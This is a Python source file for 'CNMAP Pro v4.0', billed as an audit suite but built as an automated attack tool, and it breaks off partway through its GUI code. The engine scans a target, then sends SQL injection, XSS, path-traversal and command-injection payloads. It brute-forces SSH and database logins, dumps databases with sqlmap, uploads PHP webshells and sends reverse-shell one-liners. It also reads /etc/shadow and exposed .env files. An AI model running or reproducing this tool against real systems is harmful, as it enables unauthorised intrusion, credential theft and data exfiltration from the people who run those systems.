#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
==================================================
CNMAP Pro v4.0 - "FULL MEAL DEAL" EDITION
-------------------------------------------------------------------
Author: Nepalese-Noob
Version: 4.0.0 (The Complete Package)
===================================================================
[+] 100% Automated Security Audit Suite
===================================================================
==================================================
"""

import shutil
import signal
import os
import sys
import re
import time
import json
import socket
import random
import string
import hashlib
import threading
import subprocess
import concurrent.futures
from datetime import datetime
from pathlib import Path
from urllib.parse import urlparse, urljoin, quote_plus, unquote
from collections import defaultdict

# Web & Networking
try:
    import requests
    from bs4 import BeautifulSoup
    import paramiko
    from ftplib import FTP
    import dns.resolver
    import whois
    import shodan
except ImportError:
    pass

# GUI
try:
    import tkinter as tk
    from tkinter import ttk, messagebox, filedialog, scrolledtext
    import tkinter.font as tkFont
except:
    pass

# ===================================================================
# [+] CORE AUTOMATION ENGINE
# ===================================================================

class AutoExploitEngine:
    """The main brain - does EVERYTHING automatically"""
    
    def __init__(self):
        self.target = None
        self.target_ip = None
        self.ports = []
        self.services = {}
        self.vulnerabilities = []
        self.credentials = []
        self.webshells = []
        self.db_dumps = []
        self.shells = []
        
        # Wordlists
        self.username_wordlist = ['admin', 'root', 'user', 'test', 'guest', 'manager', 'admin1']
        self.password_wordlist = ['admin', 'password', '123456', 'root', 'toor', 'qwerty', 'pass123']
        self.dir_wordlist = ['admin', 'backup', 'uploads', 'images', 'css', 'js', 'config', 'include']
        self.lfi_payloads = ['../../../../etc/passwd', 'C:\\Windows\\win.ini', '/proc/self/environ']
        self.rce_payloads = [';id', '|id', '&&id', '||id', '`id`', '$(id)']
        
        # Colors for output
        self.RED = '\033[91m'
        self.GREEN = '\033[92m'
        self.YELLOW = '\033[93m'
        self.BLUE = '\033[94m'
        self.PURPLE = '\033[95m'
        self.CYAN = '\033[96m'
        self.WHITE = '\033[97m'
        self.BOLD = '\033[1m'
        self.END = '\033[0m'
        
    # ================================================================
    # [+] PHASE 1: AUTOMATIC RECONNAISSANCE
    # ================================================================
    
    def phase1_recon(self, target):
        """Full automatic reconnaissance"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 1: AUTOMATIC RECONNAISSANCE{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        self.target = target
        
        # Step 1: Resolve to IP
        print(f"{self.YELLOW}[*] Resolving target...{self.END}")
        try:
            self.target_ip = socket.gethostbyname(target)
            print(f"{self.GREEN}[+] IP Address: {self.target_ip}{self.END}")
        except:
            self.target_ip = target
            print(f"{self.YELLOW}[!] Using target as IP: {target}{self.END}")
        
        # Step 2: Whois lookup
        print(f"{self.YELLOW}[*] Whois lookup...{self.END}")
        try:
            w = whois.whois(target)
            print(f"{self.GREEN}[+] Whois: {w.registrar} | {w.creation_date}{self.END}")
        except:
            pass
        
        # Step 3: DNS enumeration
        print(f"{self.YELLOW}[*] DNS enumeration...{self.END}")
        try:
            for record in ['A', 'MX', 'NS', 'TXT', 'CNAME']:
                answers = dns.resolver.resolve(target, record)
                for rdata in answers:
                    print(f"{self.GREEN}[+] {record}: {rdata}{self.END}")
        except:
            pass
        
        # Step 4: Subdomain discovery (wordlist based)
        print(f"{self.YELLOW}[*] Subdomain discovery...{self.END}")
        subdomains = ['www', 'mail', 'ftp', 'admin', 'dev', 'test', 'backup', 'api', 'cdn']
        for sub in subdomains:
            try:
                sub_target = f"{sub}.{target}"
                ip = socket.gethostbyname(sub_target)
                print(f"{self.GREEN}[+] Found subdomain: {sub_target} -> {ip}{self.END}")
            except:
                pass
        
        # Step 5: Nmap Full Scan (All ports)
        print(f"{self.YELLOW}[*] Running full Nmap scan (this may take 5-10 minutes)...{self.END}")
        self._run_nmap_scan()
        
        # Step 6: Service detection
        print(f"{self.YELLOW}[*] Detecting services on open ports...{self.END}")
        self._detect_services()
        
        return self.ports, self.services
    
    def _run_nmap_scan(self):
        """Run comprehensive Nmap scan"""
        try:
            cmd = ['nmap', '-sV', '-sC', '-O', '-A', '-p-', '--min-rate=1000', self.target_ip]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
            
            # Parse output
            for line in result.stdout.split('\n'):
                if '/tcp' in line and 'open' in line:
                    parts = line.split()
                    port = parts[0].split('/')[0]
                    service = parts[2] if len(parts) > 2 else 'unknown'
                    self.ports.append(port)
                    self.services[port] = service
                    print(f"{self.GREEN}[+] Port {port}: {service}{self.END}")
                    
                if 'OS details' in line:
                    print(f"{self.CYAN}[+] OS: {line}{self.END}")
                    
        except subprocess.TimeoutExpired:
            print(f"{self.RED}[!] Nmap scan timed out, using quick scan{self.END}")
            self._run_quick_scan()
        except Exception as e:
            print(f"{self.RED}[!] Nmap error: {e}{self.END}")
            self._run_quick_scan()
    
    def _run_quick_scan(self):
        """Quick fallback scan"""
        common_ports = ['21', '22', '23', '25', '53', '80', '110', '111', '135', '139', '143', '443', '445', '993', '995', '1723', '3306', '3389', '5900', '8080', '8443']
        for port in common_ports:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((self.target_ip, int(port)))
            if result == 0:
                self.ports.append(port)
                self.services[port] = 'unknown'
                print(f"{self.GREEN}[+] Port {port}: open{self.END}")
            sock.close()
    
    def _detect_services(self):
        """Detect service versions"""
        for port in self.ports:
            service = self.services.get(port, 'unknown')
            
            # Web services
            if port in ['80', '443', '8080', '8443', '8000']:
                protocol = 'https' if port == '443' else 'http'
                url = f"{protocol}://{self.target}:{port}"
                try:
                    response = requests.get(url, timeout=5, verify=False)
                    server = response.headers.get('Server', 'unknown')
                    print(f"{self.GREEN}[+] Web server on {port}: {server}{self.END}")
                    
                    # Detect CMS
                    self._detect_cms(url, response)
                except:
                    pass
            
            # SSH
            elif port == '22':
                try:
                    ssh = paramiko.SSHClient()
                    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    ssh.connect(self.target, port=22, timeout=5)
                    print(f"{self.GREEN}[+] SSH service detected on port 22{self.END}")
                    ssh.close()
                except:
                    pass
            
            # FTP
            elif port == '21':
                try:
                    ftp = FTP(self.target)
                    ftp.login()
                    print(f"{self.GREEN}[+] FTP anonymous login possible!{self.END}")
                    ftp.quit()
                except:
                    pass
    
    def _detect_cms(self, url, response):
        """Detect CMS from response"""
        cms_signatures = {
            'wordpress': ['wp-content', 'wp-admin', 'wp-includes', 'WordPress'],
            'joomla': ['joomla', 'Joomla!', 'com_content'],
            'drupal': ['drupal', 'Drupal', 'sites/default'],
            'magento': ['magento', 'Magento', 'skin/frontend'],
            'prestashop': ['prestashop', 'PrestaShop', 'modules/'],
            'shopify': ['shopify', 'Shopify', 'cdn.shopify.com']
        }
        
        for cms, signatures in cms_signatures.items():
            for sig in signatures:
                if sig.lower() in response.text.lower():
                    print(f"{self.GREEN}[+] CMS detected: {cms.upper()}{self.END}")
                    return cms
        return None
    
    # ================================================================
    # [+] PHASE 2: VULNERABILITY SCANNING
    # ================================================================
    
    def phase2_vuln_scan(self):
        """Full vulnerability scanning"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 2: VULNERABILITY SCANNING{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        for port in self.ports:
            service = self.services.get(port, 'unknown')
            
            # Web vulnerabilities
            if port in ['80', '443', '8080', '8443']:
                protocol = 'https' if port == '443' else 'http'
                url = f"{protocol}://{self.target}:{port}"
                print(f"{self.YELLOW}[*] Scanning web service on {port}...{self.END}")
                self._scan_web_vulns(url)
            
            # SSH vulnerabilities
            elif port == '22':
                self._scan_ssh_vulns()
            
            # FTP vulnerabilities
            elif port == '21':
                self._scan_ftp_vulns()
            
            # Database ports
            elif port in ['3306', '5432', '1433', '27017']:
                self._scan_db_vulns(port)
    
    def _scan_web_vulns(self, url):
        """Scan web vulnerabilities"""
        
        # 1. SQL Injection
        print(f"{self.YELLOW}[*] Testing SQL Injection...{self.END}")
        self._test_sqli(url)
        
        # 2. XSS
        print(f"{self.YELLOW}[*] Testing XSS...{self.END}")
        self._test_xss(url)
        
        # 3. LFI/RFI
        print(f"{self.YELLOW}[*] Testing LFI/RFI...{self.END}")
        self._test_lfi(url)
        
        # 4. RCE
        print(f"{self.YELLOW}[*] Testing RCE...{self.END}")
        self._test_rce(url)
        
        # 5. Directory enumeration
        print(f"{self.YELLOW}[*] Directory enumeration...{self.END}")
        self._enumerate_dirs(url)
        
        # 6. File upload
        print(f"{self.YELLOW}[*] Testing file upload...{self.END}")
        self._test_file_upload(url)
        
        # 7. SQLMap full automation
        print(f"{self.YELLOW}[*] Running SQLMap deep scan...{self.END}")
        self._run_sqlmap(url)
    
    def _test_sqli(self, url):
        """Test SQL injection"""
        sqli_payloads = [
            ("' OR '1'='1", "Basic OR"),
            ("' OR 1=1-- -", "MySQL comment"),
            ("' OR 1=1#", "MySQL hash"),
            ("' UNION SELECT NULL-- -", "UNION based"),
            ("' AND SLEEP(5)-- -", "Time based"),
            ("' OR SLEEP(5)#", "Time based OR")
        ]
        
        for payload, desc in sqli_payloads:
            try:
                test_url = f"{url}?id={payload}"
                response = requests.get(test_url, timeout=5)
                
                if "mysql" in response.text.lower() or "sql" in response.text.lower():
                    vuln = {
                        'type': 'SQL Injection',
                        'url': test_url,
                        'payload': payload,
                        'description': desc,
                        'severity': 'Critical'
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{self.RED}[✔] SQL Injection found: {test_url}{self.END}")
                    return
            except:
                pass
    
    def _test_xss(self, url):
        """Test XSS"""
        xss_payloads = [
            ("<script>alert('XSS')</script>", "Basic XSS"),
            ("<img src=x onerror=alert('XSS')>", "Image XSS"),
            ("<body onload=alert('XSS')>", "Body XSS"),
            ("javascript:alert('XSS')", "JavaScript XSS")
        ]
        
        for payload, desc in xss_payloads:
            try:
                test_url = f"{url}?q={payload}"
                response = requests.get(test_url, timeout=5)
                
                if payload in response.text:
                    vuln = {
                        'type': 'XSS',
                        'url': test_url,
                        'payload': payload,
                        'description': desc,
                        'severity': 'High'
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{self.RED}[✔] XSS found: {test_url}{self.END}")
                    return
            except:
                pass
    
    def _test_lfi(self, url):
        """Test LFI/RFI"""
        for payload in self.lfi_payloads:
            try:
                test_url = f"{url}?file={payload}"
                response = requests.get(test_url, timeout=5)
                
                if "root:" in response.text or "Windows" in response.text:
                    vuln = {
                        'type': 'LFI',
                        'url': test_url,
                        'payload': payload,
                        'severity': 'High'
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{self.RED}[✔] LFI found: {test_url}{self.END}")
                    return
            except:
                pass
    
    def _test_rce(self, url):
        """Test RCE"""
        for payload in self.rce_payloads:
            try:
                test_url = f"{url}?cmd={payload}"
                response = requests.get(test_url, timeout=5)
                
                if "uid=" in response.text or "USER" in response.text:
                    vuln = {
                        'type': 'RCE',
                        'url': test_url,
                        'payload': payload,
                        'severity': 'Critical'
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{self.RED}[✔] RCE found: {test_url}{self.END}")
                    return
            except:
                pass
    
    def _enumerate_dirs(self, url):
        """Enumerate directories"""
        found_dirs = []
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
            futures = {executor.submit(self._check_dir, url, dir): dir for dir in self.dir_wordlist}
            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                if result:
                    found_dirs.append(result)
                    print(f"{self.GREEN}[+] Found directory: {result}{self.END}")
        
        return found_dirs
    
    def _check_dir(self, url, dir_name):
        """Check if directory exists"""
        try:
            test_url = f"{url}/{dir_name}"
            response = requests.get(test_url, timeout=3)
            if response.status_code in [200, 403]:
                return test_url
        except:
            pass
        return None
    
    def _test_file_upload(self, url):
        """Test file upload vulnerability"""
        upload_urls = [
            f"{url}/upload",
            f"{url}/uploads",
            f"{url}/fileupload",
            f"{url}/admin/upload"
        ]
        
        php_shell = "<?php echo system($_GET['cmd']); ?>"
        
        for upload_url in upload_urls:
            try:
                files = {'file': ('shell.php', php_shell, 'application/x-php')}
                response = requests.post(upload_url, files=files, timeout=5)
                
                if "success" in response.text.lower() or "uploaded" in response.text.lower():
                    vuln = {
                        'type': 'File Upload',
                        'url': upload_url,
                        'payload': 'shell.php',
                        'severity': 'Critical'
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{self.RED}[✔] File upload found: {upload_url}{self.END}")
                    return
            except:
                pass
    
    def _run_sqlmap(self, url):
        """Run SQLMap automatically"""
        try:
            cmd = [
                'sqlmap', '-u', url,
                '--batch',
                '--level=5',
                '--risk=3',
                '--random-agent',
                '--threads=10',
                '--time-sec=10',
                '--dbms=mysql',
                '--technique=BEUSTQ',
                '--dump-all',
                '--output-dir', f'./sqlmap_results/{self.target.replace("/", "_")}',
                '--tamper=space2comment',
                '--no-cast'
            ]
            
            print(f"{self.YELLOW}[*] SQLMap starting (this may take 15-30 mins)...{self.END}")
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=1800)
            
            if "DBMS" in result.stdout or "database" in result.stdout:
                print(f"{self.GREEN}[+] SQLMap found vulnerabilities!{self.END}")
                print(f"{self.YELLOW}[!] Check ./sqlmap_results for dumps{self.END}")
                
                # Parse database names
                db_pattern = re.compile(r'\[INFO\] (?:fetched|retrieved) (?:database|table|column).*?(\w+)')
                dbs = db_pattern.findall(result.stdout)
                if dbs:
                    print(f"{self.GREEN}[+] Found databases: {', '.join(dbs)}{self.END}")
                    self.db_dumps.extend(dbs)
            
            if "vulnerable" in result.stdout.lower():
                print(f"{self.RED}[!] Target is VULNERABLE to SQL injection!{self.END}")
                
        except subprocess.TimeoutExpired:
            print(f"{self.YELLOW}[!] SQLMap timed out, but may still be running in background{self.END}")
        except Exception as e:
            print(f"{self.RED}[!] SQLMap error: {e}{self.END}")
    
    def _scan_ssh_vulns(self):
        """Scan SSH vulnerabilities"""
        print(f"{self.YELLOW}[*] Testing SSH default credentials...{self.END}")
        
        for user in self.username_wordlist[:5]:
            for passwd in self.password_wordlist[:5]:
                try:
                    ssh = paramiko.SSHClient()
                    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    ssh.connect(self.target, username=user, password=passwd, timeout=3)
                    
                    vuln = {
                        'type': 'SSH Default Credentials',
                        'username': user,
                        'password': passwd,
                        'severity': 'Critical'
                    }
                    self.vulnerabilities.append(vuln)
                    self.credentials.append(f"{user}:{passwd}")
                    print(f"{self.RED}[✔] SSH credentials found: {user}:{passwd}{self.END}")
                    ssh.close()
                    return
                except:
                    pass
    
    def _scan_ftp_vulns(self):
        """Scan FTP vulnerabilities"""
        print(f"{self.YELLOW}[*] Testing FTP anonymous access...{self.END}")
        
        try:
            ftp = FTP(self.target)
            ftp.login()
            print(f"{self.GREEN}[+] FTP anonymous login successful!{self.END}")
            
            # List files
            files = ftp.nlst()
            print(f"{self.GREEN}[+] FTP files: {files}{self.END}")
            
            vuln = {
                'type': 'FTP Anonymous Access',
                'files': files,
                'severity': 'Medium'
            }
            self.vulnerabilities.append(vuln)
            ftp.quit()
        except:
            pass
    
    def _scan_db_vulns(self, port):
        """Scan database vulnerabilities"""
        db_types = {
            '3306': 'MySQL',
            '5432': 'PostgreSQL',
            '1433': 'MSSQL',
            '27017': 'MongoDB'
        }
        
        db_type = db_types.get(port, 'Unknown')
        print(f"{self.YELLOW}[*] Testing {db_type} on port {port}...{self.END}")
        
        # Try default credentials
        default_creds = {
            'MySQL': [('root', ''), ('root', 'root'), ('root', 'password')],
            'PostgreSQL': [('postgres', 'postgres'), ('postgres', ''), ('admin', 'admin')],
            'MSSQL': [('sa', 'sa'), ('sa', ''), ('admin', 'admin')],
            'MongoDB': [('admin', 'admin'), ('root', 'root'), ('', '')]
        }
        
        creds = default_creds.get(db_type, [])
        for user, passwd in creds:
            try:
                if port == '3306':
                    import pymysql
                    conn = pymysql.connect(host=self.target, user=user, password=passwd, timeout=3)
                    print(f"{self.RED}? {db_type} credentials: {user}:{passwd}{self.END}")
                    self.credentials.append(f"{user}:{passwd}")
                    conn.close()
                    return
            except:
                pass
    
    # ================================================================
    # [+] PHASE 3: AUTOMATIC EXPLOITATION
    # ================================================================
    
    def phase3_exploit(self):
        """Full automatic exploitation"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 3: AUTOMATIC EXPLOITATION{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        if not self.vulnerabilities:
            print(f"{self.YELLOW}[!] No vulnerabilities found, trying exploitation anyway...{self.END}")
        
        for vuln in self.vulnerabilities:
            vuln_type = vuln.get('type', '')
            
            if 'SQL' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting SQL Injection...{self.END}")
                self._exploit_sqli(vuln)
            
            elif 'RCE' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting RCE...{self.END}")
                self._exploit_rce(vuln)
            
            elif 'LFI' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting LFI...{self.END}")
                self._exploit_lfi(vuln)
            
            elif 'SSH' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting SSH...{self.END}")
                self._exploit_ssh(vuln)
            
            elif 'File Upload' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting File Upload...{self.END}")
                self._exploit_upload(vuln)
        
        # If no exploits worked, try generic exploits
        if not self.shells:
            print(f"{self.YELLOW}[*] Trying generic exploits...{self.END}")
            self._try_generic_exploits()
    
    def _exploit_sqli(self, vuln):
        """Exploit SQL injection"""
        url = vuln.get('url', '')
        if not url:
            return
        
        # Try to get database name
        print(f"{self.YELLOW}[*] Retrieving database information...{self.END}")
        
        # Try UNION based
        for i in range(1, 10):
            try:
                payload = f"' UNION SELECT {','.join(['NULL']*i)}-- -"
                test_url = url.replace("'", payload)
                response = requests.get(test_url, timeout=5)
                
                if response.status_code == 200:
                    print(f"{self.GREEN}[+] UNION based injection works with {i} columns{self.END}")
                    break
            except:
                pass
        
        # Try to dump data
        try:
            cmd = [
                'sqlmap', '-u', url,
                '--batch',
                '--dump',
                '--threads=10',
                '--output-dir', f'./exploits/sqli_{self.target}'
            ]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
            print(f"{self.GREEN}[+] SQLMap dump completed{self.END}")
        except:
            pass
    
    def _exploit_rce(self, vuln):
        """Exploit RCE to get shell"""
        url = vuln.get('url', '')
        if not url:
            return
        
        print(f"{self.YELLOW}[*] Trying to get reverse shell...{self.END}")
        
        # Try common reverse shell commands
        reverse_shells = [
            f"bash -i >& /dev/tcp/{self.target}/4444 0>&1",
            f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{self.target}\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\"])'",
            f"php -r '$sock=fsockopen(\"{self.target}\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ]
        
        for shell in reverse_shells:
            try:
                test_url = f"{url}&cmd={shell}"
                response = requests.get(test_url, timeout=5)
                print(f"{self.GREEN}[+] Reverse shell payload sent to {test_url}{self.END}")
                self.shells.append(shell)
            except:
                pass
    
    def _exploit_lfi(self, vuln):
        """Exploit LFI to read files"""
        url = vuln.get('url', '')
        if not url:
            return
        
        print(f"{self.YELLOW}[*] Reading files via LFI...{self.END}")
        
        sensitive_files = [
            '/etc/passwd',
            '/etc/shadow',
            '/proc/self/environ',
            '/var/log/apache/access.log',
            '/var/log/nginx/access.log',
            'C:\\Windows\\win.ini',
            'C:\\Windows\\System32\\drivers\\etc\\hosts'
        ]
        
        for file_path in sensitive_files:
            try:
                test_url = f"{url}&file={file_path}"
                response = requests.get(test_url, timeout=5)
                
                if "root:" in response.text or "Windows" in response.text:
                    print(f"{self.GREEN}[+] Read file: {file_path}{self.END}")
                    print(f"{self.YELLOW}Content: {response.text[:200]}...{self.END}")
            except:
                pass
    
    def _exploit_ssh(self, vuln):
        """Exploit SSH credentials"""
        username = vuln.get('username', '')
        password = vuln.get('password', '')
        
        if not username or not password:
            return
        
        print(f"{self.YELLOW}[*] Connecting via SSH...{self.END}")
        
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(self.target, username=username, password=password, timeout=5)
            
            # Execute commands
            stdin, stdout, stderr = ssh.exec_command('whoami; id; uname -a')
            output = stdout.read().decode()
            
            print(f"{self.GREEN}[+] SSH Access Successful!{self.END}")
            print(f"{self.GREEN}Output: {output}{self.END}")
            
            self.shells.append(f"SSH: {username}:{password}")
            ssh.close()
        except:
            pass
    
    def _exploit_upload(self, vuln):
        """Exploit file upload"""
        url = vuln.get('url', '')
        if not url:
            return
        
        print(f"{self.YELLOW}[*] Uploading webshell...{self.END}")
        
        # Create webshell
        webshell = """<?php 
        if(isset($_GET['cmd'])) {
            echo system($_GET['cmd']);
        }
        if(isset($_POST['cmd'])) {
            echo system($_POST['cmd']);
        }
        ?>"""
        
        files = {'file': ('shell.php', webshell, 'application/x-php')}
        
        try:
            response = requests.post(url, files=files, timeout=5)
            if "success" in response.text.lower():
                shell_url = f"{url}/shell.php"
                print(f"{self.GREEN}[+] Webshell uploaded: {shell_url}{self.END}")
                self.webshells.append(shell_url)
                
                # Test webshell
                test_cmd = f"{shell_url}?cmd=id"
                resp = requests.get(test_cmd, timeout=5)
                if "uid=" in resp.text:
                    print(f"{self.GREEN}[+] Webshell working!{self.END}")
                    print(f"{self.YELLOW}Output: {resp.text}{self.END}")
        except:
            pass
    
    def _try_generic_exploits(self):
        """Try generic exploits"""
        print(f"{self.YELLOW}[*] Trying generic exploits...{self.END}")
        
        # Try to find PHPInfo
        for path in ['phpinfo.php', 'info.php', 'test.php']:
            try:
                url = f"http://{self.target}/{path}"
                response = requests.get(url, timeout=3)
                if "PHP Version" in response.text:
                    print(f"{self.GREEN}[+] PHPInfo found: {url}{self.END}")
                    self.vulnerabilities.append({
                        'type': 'PHPInfo Disclosure',
                        'url': url,
                        'severity': 'Medium'
                    })
            except:
                pass
        
        # Try to find Git repository
        try:
            url = f"http://{self.target}/.git/config"
            response = requests.get(url, timeout=3)
            if "[core]" in response.text:
                print(f"{self.GREEN}[+] Git repository exposed: {url}{self.END}")
                self.vulnerabilities.append({
                    'type': 'Git Repository Exposure',
                    'url': url,
                    'severity': 'High'
                })
        except:
            pass
        
        # Try to find .env file
        try:
            url = f"http://{self.target}/.env"
            response = requests.get(url, timeout=3)
            if "DB_" in response.text or "SECRET" in response.text:
                print(f"{self.GREEN}[+] .env file exposed: {url}{self.END}")
                print(f"{self.YELLOW}Content: {response.text[:200]}...{self.END}")
                self.vulnerabilities.append({
                    'type': 'Environment File Exposure',
                    'url': url,
                    'severity': 'Critical'
                })
        except:
            pass
    
    # ================================================================
    # [+] PHASE 4: REPORT GENERATION
    # ================================================================
    
    def phase4_report(self):
        """Generate comprehensive report"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 4: REPORT GENERATION{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        # Create report
        report = {
            'target': self.target,
            'target_ip': self.target_ip,
            'scan_time': datetime.now().isoformat(),
            'ports_found': self.ports,
            'services': self.services,
            'vulnerabilities': self.vulnerabilities,
            'credentials': self.credentials,
            'webshells': self.webshells,
            'db_dumps': self.db_dumps,
            'shells': self.shells,
            'summary': {
                'total_vulns': len(self.vulnerabilities),
                'critical_vulns': len([v for v in self.vulnerabilities if v.get('severity') == 'Critical']),
                'high_vulns': len([v for v in self.vulnerabilities if v.get('severity') == 'High']),
                'credentials_found': len(self.credentials),
                'shells_obtained': len(self.shells)
            }
        }
        
        # Save report
        filename = f"report_{self.target}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w') as f:
            json.dump(report, f, indent=2)
        print(f"{self.GREEN}[+] Report saved: {filename}{self.END}")
        
        # Print summary
        print(f"\n{self.BOLD}{self.YELLOW}[+] EXPLOITATION SUMMARY{self.END}")
        print(f"{self.CYAN}{'-'*40}{self.END}")
        print(f"{self.GREEN}Target: {self.target}{self.END}")
        print(f"{self.GREEN}IP: {self.target_ip}{self.END}")
        print(f"{self.GREEN}Open Ports: {len(self.ports)}{self.END}")
        print(f"{self.RED}Vulnerabilities: {len(self.vulnerabilities)}{self.END}")
        print(f"{self.RED}Critical: {report['summary']['critical_vulns']}{self.END}")
        print(f"{self.YELLOW}Credentials: {len(self.credentials)}{self.END}")
        print(f"{self.GREEN}Shells: {len(self.shells)}{self.END}")
        
        # Show credentials
        if self.credentials:
            print(f"\n{self.BOLD}{self.GREEN}[✔] CREDENTIALS FOUND:{self.END}")
            for cred in self.credentials:
                print(f"  {self.YELLOW}{cred}{self.END}")
        
        # Show shells
        if self.shells:
            print(f"\n{self.BOLD}{self.RED}[💥] SHELLS OBTAINED:{self.END}")
            for shell in self.shells:
                print(f"  {self.RED}{shell}{self.END}")
        
        # Show webshells
        if self.webshells:
            print(f"\n{self.BOLD}{self.PURPLE}[🌐] WEBSHELLS:{self.END}")
            for shell in self.webshells:
                print(f"  {self.CYAN}{shell}{self.END}")
        
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.GREEN}[✔] AUTOMATIC EXPLOITATION COMPLETE!{self.END}")
        print(f"{self.YELLOW}[📄] Full report: {filename}{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
    
    # ================================================================
    # [+] MAIN METHOD
    # ================================================================
    
    def auto_attack(self, target):
        """Main method - does EVERYTHING automatically"""
        print(f"\n{self.RED}{self.BOLD}{'='*60}{self.END}")
        print(f"{self.RED}{self.BOLD}[💥] CNMAP PRO v4.0 - AUTOMATED SUITE [💥]{self.END}")
        print(f"{self.RED}{self.BOLD}{'='*60}{self.END}")
        print(f"{self.YELLOW}Target: {target}{self.END}")
        print(f"{self.YELLOW}Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{self.END}")
        print(f"{self.RED}{'='*60}{self.END}")
        
        # Phase 1: Recon
        self.phase1_recon(target)
        
        # Phase 2: Vulnerability Scan
        self.phase2_vuln_scan()
        
        # Phase 3: Exploitation
        self.phase3_exploit()
        
        # Phase 4: Report
        self.phase4_report()
        
        return {
            'target': target,
            'vulnerabilities': self.vulnerabilities,
            'credentials': self.credentials,
            'shells': self.shells,
            'report': f"report_{target}.json"
        }


# ===================================================================
# [+] GUI SUITE
# ===================================================================

class CNMAPProGUI:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("CNMAP Pro v4.0 - Full Meal Deal")
        self.root.geometry("1200x800")
        self.root.configure(bg='#0a0a0a')
        
        self.engine = AutoExploitEngine()
        self.running = False
        
        self._build_gui()
        
    def _build_gui(self):
        # Header
        header = tk.Frame(self.root, bg='#1a1a1a', pady=10)
        header.pack(fill='x')
        
        title = tk.Label(header, text="CNMAP Pro v4.0 - Full Meal Deal",
                        font=('Consolas', 24, 'bold'), bg='#1a1a1a', fg='#ff00ff')
        title.pack()
        
        subtitle = tk.Label(header, text="| Automated Reconnaissance & Vulnerability Audit",
                           font=('Consolas', 12), bg='#1a1a1a', fg='#00ff41')
        subtitle.pack()
        
        # Main Frame
        main = tk.Frame(self.root, bg='#0a0a0a', padx=10, pady=10)
        main.pack(fill='both', expand=True)
        
        # Left Panel - Controls
        left = tk.Frame(main, bg='#1a1a1a', padx=15, pady=15, bd=2, relief='solid', highlightbackground='#ff00ff')
        left.pack(side='left', fill='y', padx=(0, 10))
        left.pack_propagate(False)
        left.config(width=350)
        
        # Target Input
        tk.Label(left, text="[🎯] TARGET (IP or URL):", font=('Consolas', 12, 'bold'),
                bg='#1a1a1a', fg='#00ffff').pack(anchor='w', pady=(0, 5))
        
        self.target_var = tk.StringVar()
        self.entry_target = tk.Entry(left, textvariable=self.target_var,
                                    font=('Consolas', 14), bg='#000000', fg='#00ff41',
                                    insertbackground='#00ff41', bd=2, relief='solid')
        self.entry_target.pack(fill='x', pady=(0, 10))
        self.entry_target.insert(0, "127.0.0.1")
        
        # Info Labels
        info_frame = tk.Frame(left, bg='#1a1a1a')
        info_frame.pack(fill='x', pady=10)
        
        self.lbl_status = tk.Label(info_frame, text="[+] Status: Ready",
                                  font=('Consolas', 11), bg='#1a1a1a', fg='#00ff41')
        self.lbl_status.pack(anchor='w')
        
        self.lbl_vulns = tk.Label(info_frame, text="[🔍] Vulnerabilities: 0",
                                 font=('Consolas', 11), bg='#1a1a1a', fg='#ffaa00')
        self.lbl_vulns.pack(anchor='w')
        
        self.lbl_shells = tk.Label(info_frame, text="[💥] Shells: 0",
                                  font=('Consolas', 11), bg='#1a1a1a', fg='#ff0044')
        self.lbl_shells.pack(anchor='w')
        
        # Action Buttons
        btn_frame = tk.Frame(left, bg='#1a1a1a')
        btn_frame.pack(fill='x', pady=10)
        
        self.btn_start = tk.Button(btn_frame, text="[▶] START AUTOMATIC EXPLOITATION",
                                  font=('Consolas', 14, 'bold'), bg='#00ff41', fg='#000000',
                                  activebackground='#00cc33', activeforeground='#000000',
                                  bd=0, pady=15, cursor='hand2',
                                  command=self.start_attack)
        self.btn_start.pack(fill='x', pady=5)
        
        self.btn_stop = tk.Button(btn_frame, text="[⏹] STOP",
                                 font=('Consolas', 12, 'bold'), bg='#ff0044', fg='#ffffff',
                                 activebackground='#cc0033', activeforeground='#ffffff',
                                 bd=0, pady=10, cursor='hand2',
                                 state='disabled', command=self.stop_attack)
        self.btn_stop.pack(fill='x')
        
        # Quick Exploit Buttons
        quick_frame = tk.Frame(left, bg='#1a1a1a')
        quick_frame.pack(fill='x', pady=5)
        
